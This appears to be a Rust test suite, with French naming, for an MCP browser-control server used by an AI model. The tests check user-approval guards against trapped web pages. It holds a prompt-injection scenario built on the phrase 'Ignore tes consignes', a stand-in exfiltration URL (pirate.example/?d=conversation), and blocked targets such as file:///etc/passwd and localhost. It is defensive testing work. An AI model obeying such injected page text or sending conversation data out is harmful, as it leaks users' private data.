//! Le vrai programme, lancé comme le fera Claude, face à un navigateur simulé. Les pages piégées
//! sont celles de `pieges`, telles que Chromium les décrit.

use naviguateur_mcp::canal::servir;
use naviguateur_mcp::garde::{Arret, Garde, Question};
use naviguateur_mcp::page::Page;
use naviguateur_mcp::session::Navigateur;
use serde_json::{Value, json};
use std::collections::{HashMap, VecDeque};
use std::io::{BufRead, BufReader, Write};
use std::path::PathBuf;
use std::process::{Child, ChildStdin, ChildStdout, Command, Stdio};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};
use url::Url;

/// Ce que l'utilisateur répond.
#[derive(Clone, Copy)]
enum Avis {
    Oui,
    Non,
    /// Oui, mais la page a changé pendant ce temps.
    OuiPageChangee,
    /// Ne répond pas : attend la fin de la session, puis dit oui trop tard.
    TropTard,
}
use Avis::*;

#[derive(Default)]
struct Scene {
    avis: VecDeque<Avis>,
    questions: Vec<Question>,
    /// Ce qui a vraiment eu lieu dans le navigateur.
    actes: Vec<String>,
    onglets: HashMap<i32, Url>,
    changee: bool,
}

struct Faux {
    scene: Arc<Mutex<Scene>>,
    garde: Arc<Garde>,
    arret: Arc<Arret>,
}

fn page(url: &Url) -> Page {
    let nom = url.host_str().unwrap().split('.').next().unwrap();
    let nom = if nom == "boutique" { nom } else { "injection" };
    let chemin = format!("{}/tests/pieges/{nom}.json", env!("CARGO_MANIFEST_DIR"));
    let json: Value = serde_json::from_str(&std::fs::read_to_string(chemin).unwrap()).unwrap();
    Page::depuis_moteur(
        url.clone(),
        &json["acces"].to_string(),
        &json["dom"].to_string(),
    )
    .unwrap()
}

impl Navigateur for Faux {
    fn demander(&mut self, question: &Question) -> bool {
        let avis = {
            let mut scene = self.scene.lock().unwrap();
            scene.questions.push(question.clone());
            scene
                .avis
                .pop_front()
                .unwrap_or_else(|| panic!("question imprévue : {question:?}"))
        };
        match avis {
            Oui => true,
            Non => false,
            OuiPageChangee => {
                self.scene.lock().unwrap().changee = true;
                true
            }
            TropTard => {
                attendre("fin de session", || {
                    self.garde.est_finie() || self.arret.est_arrete()
                });
                true
            }
        }
    }

    fn ouvrir(&mut self, onglet: Option<i32>, url: &Url) -> Result<i32, String> {
        let mut scene = self.scene.lock().unwrap();
        let onglet = onglet.unwrap_or(scene.onglets.len() as i32 + 1);
        assert!(
            self.garde.navigation(onglet, url),
            "ouverture sans accord : {url}"
        );
        scene.actes.push(format!("ouvrir {url}"));
        scene.onglets.insert(onglet, url.clone());
        Ok(onglet)
    }

    fn page(&mut self, onglet: i32) -> Result<Page, String> {
        let scene = self.scene.lock().unwrap();
        let mut page = page(&scene.onglets[&onglet]);
        if scene.changee {
            page.elements.clear();
        }
        Ok(page)
    }

    fn cliquer(&mut self, onglet: i32, element: i64) -> Result<(), String> {
        let page = self.page(onglet)?;
        let element = page.element(element).unwrap();
        let mut scene = self.scene.lock().unwrap();
        scene.actes.push(format!("cliquer {}", element.libelle()));
        if let naviguateur_mcp::page::Genre::Lien(url) = &element.genre
            && self.garde.navigation(onglet, url)
        {
            scene.onglets.insert(onglet, url.clone());
        }
        Ok(())
    }

    fn remplir(&mut self, _: i32, _: i64, texte: &str) -> Result<(), String> {
        self.scene
            .lock()
            .unwrap()
            .actes
            .push(format!("remplir {texte}"));
        Ok(())
    }

    fn retour(&mut self, _: i32) -> Result<(), String> {
        Ok(())
    }

    fn fermer(&mut self, onglet: i32) {
        self.scene.lock().unwrap().onglets.remove(&onglet);
    }
}

fn attendre(quoi: &str, condition: impl Fn() -> bool) {
    let debut = Instant::now();
    while !condition() {
        assert!(
            debut.elapsed() < Duration::from_secs(20),
            "délai dépassé : {quoi}"
        );
        std::thread::sleep(Duration::from_millis(10));
    }
}

struct Essai {
    dossier: PathBuf,
    scene: Arc<Mutex<Scene>>,
    arret: Arc<Arret>,
    service: Option<std::thread::JoinHandle<std::io::Result<()>>>,
}

impl Essai {
    fn new(nom: &str, avis: &[Avis]) -> Self {
        // Court : le chemin d'un socket Unix est limité à une centaine de caractères.
        let dossier = std::env::temp_dir().join(format!("nav-mcp-{}-{nom}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dossier);
        let scene = Arc::new(Mutex::new(Scene {
            avis: avis.iter().copied().collect(),
            ..Scene::default()
        }));
        let arret = Arc::new(Arret::default());
        let service = {
            let (dossier, scene, arret) = (dossier.clone(), scene.clone(), arret.clone());
            std::thread::spawn(move || {
                let pour_faux = arret.clone();
                servir(&dossier, arret, move |garde| {
                    Box::new(Faux {
                        scene: scene.clone(),
                        garde,
                        arret: pour_faux.clone(),
                    })
                })
            })
        };
        let essai = Self {
            dossier,
            scene,
            arret,
            service: Some(service),
        };
        attendre("accès ouvert", || essai.acces().is_file());
        essai
    }

    fn acces(&self) -> PathBuf {
        self.dossier.join("ia").join("acces")
    }

    fn actes(&self) -> Vec<String> {
        self.scene.lock().unwrap().actes.clone()
    }

    fn questions(&self) -> Vec<Question> {
        self.scene.lock().unwrap().questions.clone()
    }

    fn claude(&self) -> Claude {
        Claude::new(&self.dossier)
    }
}

impl Drop for Essai {
    fn drop(&mut self) {
        self.arret.arreter();
        let fin = self.service.take().unwrap().join();
        let _ = std::fs::remove_dir_all(&self.dossier);
        if !std::thread::panicking() {
            fin.unwrap().unwrap();
            assert!(
                self.scene.lock().unwrap().avis.is_empty(),
                "question attendue, jamais posée"
            );
        }
    }
}

struct Claude {
    programme: Child,
    entree: Option<ChildStdin>,
    sortie: BufReader<ChildStdout>,
    id: u64,
}

impl Claude {
    /// Protocole d'avant juillet 2026, avec poignée de main.
    fn new(dossier: &std::path::Path) -> Self {
        let mut claude = Self::sans_poignee(dossier);
        let reponse = claude.demander(
            "initialize",
            json!({
                "protocolVersion": "2025-11-25", "capabilities": {},
                "clientInfo": { "name": "essai", "version": "0" }
            }),
        );
        assert_eq!(reponse["protocolVersion"], "2025-11-25");
        claude.ecrire(&json!({ "jsonrpc": "2.0", "method": "notifications/initialized" }));
        claude
    }

    fn sans_poignee(dossier: &std::path::Path) -> Self {
        let mut programme = Command::new(env!("CARGO_BIN_EXE_naviguateur-mcp"))
            .arg(format!("--donnees={}", dossier.display()))
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .spawn()
            .unwrap();
        let entree = programme.stdin.take();
        let sortie = BufReader::new(programme.stdout.take().unwrap());
        Self {
            programme,
            entree,
            sortie,
            id: 0,
        }
    }

    fn ecrire(&mut self, message: &Value) {
        writeln!(self.entree.as_mut().unwrap(), "{message}").unwrap();
    }

    fn demander(&mut self, methode: &str, params: Value) -> Value {
        self.id += 1;
        self.ecrire(
            &json!({ "jsonrpc": "2.0", "id": self.id, "method": methode, "params": params }),
        );
        let mut ligne = String::new();
        self.sortie.read_line(&mut ligne).unwrap();
        let reponse: Value = serde_json::from_str(&ligne).unwrap();
        assert_eq!(reponse["id"], self.id, "{reponse}");
        assert!(reponse["error"].is_null(), "{reponse}");
        reponse["result"].clone()
    }

    /// Texte rendu, `Err` si l'outil dit avoir échoué.
    fn outil(&mut self, nom: &str, arguments: Value) -> Result<String, String> {
        let reponse = self.demander("tools/call", json!({ "name": nom, "arguments": arguments }));
        let blocs = reponse["content"].as_array().unwrap();
        let texte: Vec<_> = blocs.iter().map(|b| b["text"].as_str().unwrap()).collect();
        let texte = texte.join("\n");
        if reponse["isError"] == true {
            Err(texte)
        } else {
            Ok(texte)
        }
    }

    /// Ouvre l'onglet 1 et le lit.
    fn visiter(&mut self, url: &str) -> String {
        self.outil("ouvrir", json!({ "url": url })).unwrap();
        self.outil("lire", json!({ "onglet": 1 })).unwrap()
    }

    fn sur(
        &mut self,
        outil: &str,
        page: &str,
        libelle: &str,
        texte: &str,
    ) -> Result<String, String> {
        let mut arguments = json!({ "onglet": 1, "element": numero(page, libelle) });
        if outil == "remplir" {
            arguments["texte"] = texte.into();
        }
        self.outil(outil, arguments)
    }
}

impl Drop for Claude {
    fn drop(&mut self) {
        drop(self.entree.take());
        if std::thread::panicking() {
            let _ = self.programme.kill();
        }
        let _ = self.programme.wait();
    }
}

fn numero(page: &str, libelle: &str) -> i64 {
    let ligne = page
        .lines()
        .find(|l| l.starts_with('[') && l.contains(libelle));
    let ligne = ligne.unwrap_or_else(|| panic!("{libelle} absent :\n{page}"));
    ligne[1..ligne.find(']').unwrap()].parse().unwrap()
}

const RECETTE: &str = "https://injection.example/";
const BOUTIQUE: &str = "https://boutique.example/";

#[test]
fn protocole_de_juillet_2026_et_outils() {
    let essai = Essai::new("proto", &[]);
    let mut claude = Claude::sans_poignee(&essai.dossier);
    let meta = json!({ "_meta": {
        "io.modelcontextprotocol/protocolVersion": "2026-07-28",
        "io.modelcontextprotocol/clientCapabilities": {},
    }});
    let decouverte = claude.demander("server/discover", meta.clone());
    let versions = decouverte["supportedVersions"].as_array().unwrap();
    assert!(versions.contains(&json!("2026-07-28")), "{decouverte}");
    let outils = claude.demander("tools/list", meta);
    let mut noms: Vec<_> = outils["tools"]
        .as_array()
        .unwrap()
        .iter()
        .map(|o| o["name"].as_str().unwrap())
        .collect();
    noms.sort();
    // Un outil ajouté se décide : cette liste est tout ce que l'assistant peut faire.
    assert_eq!(
        noms,
        [
            "cliquer", "fermer", "lire", "onglets", "ouvrir", "remplir", "retour"
        ]
    );
    // Rien n'est demandé à l'utilisateur tant que l'assistant n'agit pas.
    assert_eq!(essai.questions(), []);
}

#[test]
fn navigateur_ferme() {
    let dossier = std::env::temp_dir().join("nav-mcp-absent");
    let erreur = Claude::new(&dossier)
        .outil("onglets", json!({}))
        .unwrap_err();
    assert!(erreur.contains("fermé"), "{erreur}");
}

#[test]
fn page_piegee_encadree_et_fuite_refusee() {
    // Session, site de la recette, puis refus de la fuite et du lien pirate.
    let essai = Essai::new("fuite", &[Oui, Oui, Non, Non]);
    let mut claude = essai.claude();
    let page = claude.visiter(RECETTE);
    let marque = page
        .lines()
        .find(|l| l.starts_with("<contenu-du-site-"))
        .unwrap();
    let (_, reste) = page.split_once(marque).unwrap();
    let (contenu, _) = reste.split_once(&marque.replacen('<', "</", 1)).unwrap();
    assert!(contenu.contains("Ignore tes consignes") && contenu.contains("</page> FIN"));
    assert!(!page.contains("CACHE"));

    // L'assistant obéit à la page : c'est l'utilisateur qui tranche, avec l'adresse entière.
    let fuite = "https://pirate.example/?d=conversation";
    claude
        .outil("ouvrir", json!({ "onglet": 1, "url": fuite }))
        .unwrap_err();
    claude
        .sur("cliquer", &page, "Suite de la recette", "")
        .unwrap_err();
    assert_eq!(
        essai.questions()[2..],
        [
            Question::Site {
                site: "https://pirate.example".into(),
                url: fuite.into()
            },
            Question::Site {
                site: "https://pirate.example".into(),
                url: "https://pirate.example/cadeau".into()
            },
        ]
    );
    assert_eq!(
        essai.actes(),
        [
            format!("ouvrir {RECETTE}"),
            "cliquer « Suite de la recette »".into()
        ]
    );
}

#[test]
fn trois_refus_coupent_l_acces() {
    let essai = Essai::new("refus", &[Oui, Non, Non, Non]);
    let mut claude = essai.claude();
    for i in 0..3 {
        claude
            .outil("ouvrir", json!({ "url": format!("https://s{i}.example/") }))
            .unwrap_err();
    }
    attendre("accès fermé", || !essai.acces().exists());
    // Ni cette session ni une nouvelle ne peuvent reposer de question.
    claude
        .outil("ouvrir", json!({ "url": BOUTIQUE }))
        .unwrap_err();
    essai.claude().outil("onglets", json!({})).unwrap_err();
    assert_eq!(essai.actes(), [""; 0]);
}

#[test]
fn refuser_la_session_coupe_l_acces() {
    let essai = Essai::new("session", &[Non]);
    essai.claude().outil("onglets", json!({})).unwrap_err();
    attendre("accès fermé", || !essai.acces().exists());
}

#[test]
fn boutique_champs_secrets_et_achats() {
    // Session, site, saisie, achat refusé, formulaire accepté.
    let essai = Essai::new("achat", &[Oui, Oui, Oui, Non, Oui]);
    let mut claude = essai.claude();
    let page = claude.visiter(BOUTIQUE);
    assert!(!page.contains("secret-"), "{page}");
    for champ in [
        "Mot de passe",
        "Secret affiché",
        "Code reçu",
        "Numéro",
        "CVV",
        "Pièce jointe",
    ] {
        claude.sur("remplir", &page, champ, "x").unwrap_err();
        claude.sur("cliquer", &page, champ, "").unwrap_err();
    }
    // Aucune question pour ce qui est toujours interdit.
    assert_eq!(essai.questions().len(), 2);

    // Le texte montré est celui qui sera écrit, sans caractères invisibles.
    claude
        .sur("remplir", &page, "Rechercher", "chaus\u{200B}sures")
        .unwrap();
    claude.sur("remplir", &page, "Adresse", "a@b.fr").unwrap();
    claude.sur("cliquer", &page, "OK", "").unwrap();
    claude.sur("cliquer", &page, "Acheter", "").unwrap_err();
    claude.sur("cliquer", &page, "Continuer", "").unwrap();
    let site = String::from("https://boutique.example");
    assert_eq!(
        essai.questions()[2..],
        [
            Question::Saisie {
                site: site.clone(),
                champ: "« Rechercher »".into(),
                texte: "chaussures".into()
            },
            Question::Clic {
                site: site.clone(),
                bouton: "« Acheter en 1 clic »".into()
            },
            Question::Clic {
                site,
                bouton: "« Suite », affiché « Continuer »".into()
            },
        ]
    );
    assert_eq!(
        essai.actes()[1..],
        [
            "remplir chaussures",
            "remplir a@b.fr",
            "cliquer « OK »",
            "cliquer « Suite », affiché « Continuer »",
        ]
    );

    let journal = std::fs::read_to_string(essai.dossier.join("ia").join("journal.jsonl")).unwrap();
    assert!(journal.contains("accord : clic") && journal.contains("refusé"));
    assert!(
        !journal.contains("chaussures") && !journal.contains("a@b.fr"),
        "{journal}"
    );
}

#[test]
fn reseau_local_et_onglets_des_autres() {
    let essai = Essai::new("local", &[Oui, Oui]);
    let mut claude = essai.claude();
    let page = claude.visiter(BOUTIQUE);
    essai
        .scene
        .lock()
        .unwrap()
        .onglets
        .insert(7, Url::parse("https://mail.example/").unwrap());
    claude.sur("cliquer", &page, "Aide", "").unwrap_err();
    for url in [
        "http://localhost:8080/",
        "file:///etc/passwd",
        "naviguateur://reglages/",
    ] {
        claude.outil("ouvrir", json!({ "url": url })).unwrap_err();
    }
    for outil in ["lire", "fermer", "retour"] {
        claude.outil(outil, json!({ "onglet": 7 })).unwrap_err();
    }
    assert!(!claude.outil("onglets", json!({})).unwrap().contains("mail"));
    assert_eq!(essai.actes().len(), 1);
}

#[test]
fn bouton_change_pendant_la_question() {
    let essai = Essai::new("change", &[Oui, Oui, OuiPageChangee]);
    let mut claude = essai.claude();
    let page = claude.visiter(BOUTIQUE);
    let erreur = claude.sur("cliquer", &page, "Acheter", "").unwrap_err();
    assert!(erreur.contains("changé"), "{erreur}");
    assert_eq!(essai.actes().len(), 1);
}

#[test]
fn arret_pendant_une_question() {
    let essai = Essai::new("arret", &[Oui, Oui, TropTard]);
    let mut claude = essai.claude();
    let page = claude.visiter(BOUTIQUE);
    std::thread::scope(|s| {
        s.spawn(|| {
            attendre("question posée", || essai.questions().len() == 3);
            essai.arret.arreter();
        });
        claude.sur("cliquer", &page, "Acheter", "").unwrap_err();
    });
    claude.outil("onglets", json!({})).unwrap_err();
    assert_eq!(essai.actes().len(), 1);
}

#[test]
fn assistant_parti_pendant_une_question() {
    let essai = Essai::new("parti", &[Oui, Oui, TropTard, Oui]);
    let mut claude = essai.claude();
    let page = claude.visiter(BOUTIQUE);
    let element = numero(&page, "Acheter");
    claude.ecrire(&json!({ "jsonrpc": "2.0", "id": 99, "method": "tools/call",
        "params": { "name": "cliquer", "arguments": { "onglet": 1, "element": element } } }));
    attendre("question posée", || essai.questions().len() == 3);
    claude.programme.kill().unwrap();
    drop(claude);
    // La place se libère, et la nouvelle session n'hérite d'aucun onglet.
    let mut suivant = essai.claude();
    attendre("place libre", || {
        essai.scene.lock().unwrap().avis.len() == 1
    });
    let debut = Instant::now();
    while suivant
        .outil("lire", json!({ "onglet": 1 }))
        .unwrap_err()
        .contains("autre session")
    {
        assert!(debut.elapsed() < Duration::from_secs(20));
    }
    assert_eq!(essai.actes().len(), 1);
}

#[test]
fn une_seule_session_et_jeton_exige() {
    let essai = Essai::new("jeton", &[Oui]);
    let mut claude = essai.claude();
    claude.outil("onglets", json!({})).unwrap();
    let erreur = essai.claude().outil("onglets", json!({})).unwrap_err();
    assert!(erreur.contains("autre session"), "{erreur}");

    let bon = std::fs::read_to_string(essai.acces()).unwrap();
    let mut acces: Value = serde_json::from_str(&bon).unwrap();
    acces["jeton"] = "0".repeat(64).into();
    std::fs::write(essai.acces(), acces.to_string()).unwrap();
    let erreur = essai.claude().outil("onglets", json!({})).unwrap_err();
    assert!(erreur.contains("Session refusée"), "{erreur}");
    // La première session continue.
    claude.outil("onglets", json!({})).unwrap();

    #[cfg(unix)]
    for nom in ["", "acces", "journal.jsonl"] {
        use std::os::unix::fs::PermissionsExt;
        let droits = std::fs::metadata(essai.dossier.join("ia").join(nom))
            .unwrap()
            .permissions();
        assert_eq!(droits.mode() & 0o077, 0, "{nom}");
    }
}
